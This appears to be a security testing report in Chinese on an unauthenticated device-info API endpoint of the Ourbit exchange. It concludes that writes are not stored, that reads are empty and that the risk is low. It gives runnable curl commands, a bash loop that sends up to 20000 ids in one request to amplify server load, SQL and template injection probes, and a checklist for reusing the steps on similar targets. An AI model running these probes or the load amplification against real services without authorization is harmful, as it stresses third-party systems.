# Ourbit /api/customer/monitor/device_info/submission 零凭据写读 + job 无界批量布尔查询（资源放大）

## 0. 一句话
`POST /api/customer/monitor/device_info/submission` 零 Cookie / 零 Token 即被业务层接受并回 `200 | 62B {"code":0,"msg":"success"}`；真实 DTO 只有 `id[] / memberId / endpoint / deviceInfo` 四个键，未知字段静默忽略。但写入**不落库、不可回读**（`GET .../job` 六维度全 `data:[]`），所以既不构成非预期写入也不构成 IDOR。唯一实质增量是：`id[]` 是无鉴权、无频控、**无界**的批量布尔查询器 —— 单请求 10000 个 id → `200 / 268955B / 5.2s`，20000 → `504`。

## 1. 前置 / 通道
- 零账号、零 Cookie、零 Token。
- **必须直连**：`curl --noproxy '*'`（`*.ourbit.io` 对平台 mitmproxy 出口 TLS 断连，走代理 = 全假阴性）。
- 固定头：`Accept: application/json` + `language: en-US`；写面 `Content-Type: application/json`。
- 串行 ≥0.95s。
- 主域 `www.ourbit.io` 暴露；同族 `futures.ourbit.io` 同路径为 404/9232（未注册，仅 www vhost 暴露）。

## 2. 基础四发（定端点真值与零鉴权）
```bash
B='https://www.ourbit.io'
H=(-H 'Accept: application/json' -H 'language: en-US')
J='Content-Type: application/json'

# ① 空体 → 200 / 62B {"data":[],"code":0,"msg":"success","timestamp":...}
curl -sS --noproxy '*' -X POST "${H[@]}" -H "$J" -d '{}' "$B/api/customer/monitor/device_info/submission"; echo

# ② 真实 DTO：id 必须是数组，memberId/endpoint/deviceInfo 都是 string
curl -sS --noproxy '*' -X POST "${H[@]}" -H "$J" \
  -d '{"id":[1],"memberId":"Q143875MARKER","endpoint":"WEB","deviceInfo":"eyJtYXJrZXIiOiJ4In0="}' \
  "$B/api/customer/monitor/device_info/submission"; echo
#   期望 200 / 85B {"data":[{"id":1,"result":false}],"code":0,"msg":"success"}

# ③ 回读（唯一持久化判据）
curl -sS --noproxy '*' "${H[@]}" "$B/api/customer/monitor/device_info/job?memberId=Q143875MARKER&endpoint=WEB"; echo
#   期望 恒 200 / 62B {"data":[],...}  ⇒ 不落库、不可回读

# ④ 阴性对照：未注册路径 → 404 / 9232B（Next.js/S3 404 壳），证明前面的 200 是真路由
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$B/api/customer/zzzQrandom$RANDOM/sub"
```

## 3. DTO 类型矩阵（二分出真实契约）
```
{"id":[1]}        → 85B  data:[{"id":1,"result":false}]
{"id":[1,"2",3]}  → 三元素同形（元素可转 int32：1.5→1、" 1 "→1、2147483647 通过）
{"id":[]}         → 62B  data:[]
{"id":[[1]]}      → 500
{"id":[2147483648]} / {"id":[0x1]} / {"id":[true]} → 500
{} / [] / 无 body / 坏 JSON → 59B {"code":500,"msg":"内部错误"}（唯一例外：空对象是 62B success）
uid/deviceId/os/ua/fingerprint/appVersion/platform/channel/ip/country/data 各传对象 → 全部 200/62B（未知字段静默忽略）
```

## 4. 持久化/回读全阴性（决定性，别在此误报）
- 三种 marker 写入后立即回读：自造 `memberId=Q*MARKER*`、真实名册 uid `68097313` / `43228310` ⇒ `GET .../job` 恒 `200 / 62B data:[]`。
- 同一 `id=777` 连写 3 次 + 1 次仅查询 ⇒ `result` 恒 `false`（不翻转）。
- `job` 六维度全同体：`memberId` 三态（真实 uid / 自造 / 空）、`endpoint` 8 值（WEB / WEB_SPOT / WEB_CONTRACT / WEB_OTC / WEB_AGENT / WEB_CUSTOMER / APP / H5）、`page` / `pageSize` / `limit` / `current` / `size` / `status` / `id` / `uid`、`Ucenter-Token` / `uc-token` / `Ucenter-Via` 头 ⇒ 全部 `200 / 62B data:[]`。
- `deviceInfo` 侧：无效 base64、8KB 长串、原始 JSON、任意 marker 全部 `200 / 85B 或 62B` 无异常 ⇒ 服务端根本不解析该字段，无存储型注入面、无输出编码面。
- `memberId` 读写两侧投 `' OR '1'='1`、`1;SELECT 1`、`${7*7}`、`{{7*7}}`、`68097313"` ⇒ 与基线逐字节同体，无报错、无时间差。
- CORS：`Origin=evil-*.example` / `null` 不回显 `ACAO`；仅 `Origin=https://www.ourbit.io` 回显（`ACAC:true` 但 Origin 不匹配）⇒ 无跨源读取。

## 5. 唯一实质增量：无界批量数组 = 资源放大
```bash
# 规模梯度（单请求，观察 body 大小与耗时线性增长）
for N in 1000 2000 5000 10000 20000; do
  python3 -c "import json;print(json.dumps({'id':list(range(1,$N+1))}))" > body.json
  curl -sS --noproxy '*' -X POST -H 'Accept: application/json' -H 'language: en-US' \
    -H 'Content-Type: application/json' --data-binary @body.json \
    "$B/api/customer/monitor/device_info/submission" -o r.json \
    -w "N=$N %{http_code} %{size_download}B %{time_total}s\n"
done
```
实测：1000 → `200 / 25954B / 1.12s`；2000 → `52954B / 1.42s`；5000 → `133954B / 3.16s`；10000 → `268955B / 5.20s`；20000 → `504 / 16B "error code: 504" (10.58s)`；50000/100000 → 504。
频控：10 连发空对象全部 200，13.25s 内零拦截。
`result` 值扫描：~25000 个 id 全 `false`、0 个 `true` ⇒ **不是对象存在性 oracle**，别拿它做枚举判据。

## 6. 影响边界（严格区分已成立/未成立）
成立：写面零凭据被业务层接受；读面零凭据；`id[]` 无界批量、无频控、响应与耗时可被单请求放大到 269KB / 5.2s。
不成立：写入未落库、未回读（marker 在任何回读位置都不出现）；无 code:0 之外的数据回吐（无 uid / 设备指纹 / 账户维度）；`result` 恒 false 不是 oracle；`deviceInfo` 不被解析、无注入。
定性：auth-validate control / 资源放大，severity=low。

## 7. 归因更正（避免误报）
`GET .../job?memberId=|x` 或 `^x` 会返回 `400 / 1549B HTML`，响应头 `server: cloudflare`、`content-type: text/html` —— 由 `|` `^` `[` 等字符在 **Cloudflare 边缘**触发，URL 编码（`%5B0%5D`）后即回到 `200 / 62B`。这与应用无关，不是 Tomcat 400，别记成服务端异常。

## 8. 证伪条件
(a) `job` 在任一 memberId/endpoint 形态下返回非空 `data`，或 marker 原样出现 ⇒ 持久化成立，本条「不落库」结论翻转。
(b) 10000 id 请求被限流或耗时恒定 ⇒ 无资源放大（实测线性增长至 5.2s、20k 直接 504）。
(c) `|` `^` 触发的 400 若来自源站（`server` 非 cloudflare）⇒ 应用层异常。

## 9. 复用到同类目标的顺序（省钱）
1. 先 `{}` 一发看是否 `code:0` —— 直接判该端点零鉴权；
2. 再用 `{"id":[1]}` 一发确认 DTO 形状（85B 是成功签名）；
3. **立刻做写-回读**：不回读就等于没写，别急着报 IDOR；
4. 最后才做规模梯度（1000 → 10000），20k 以上预期 504，不用试；
5. 任何 400/500 先看 `server` 头，判断是边缘还是源站。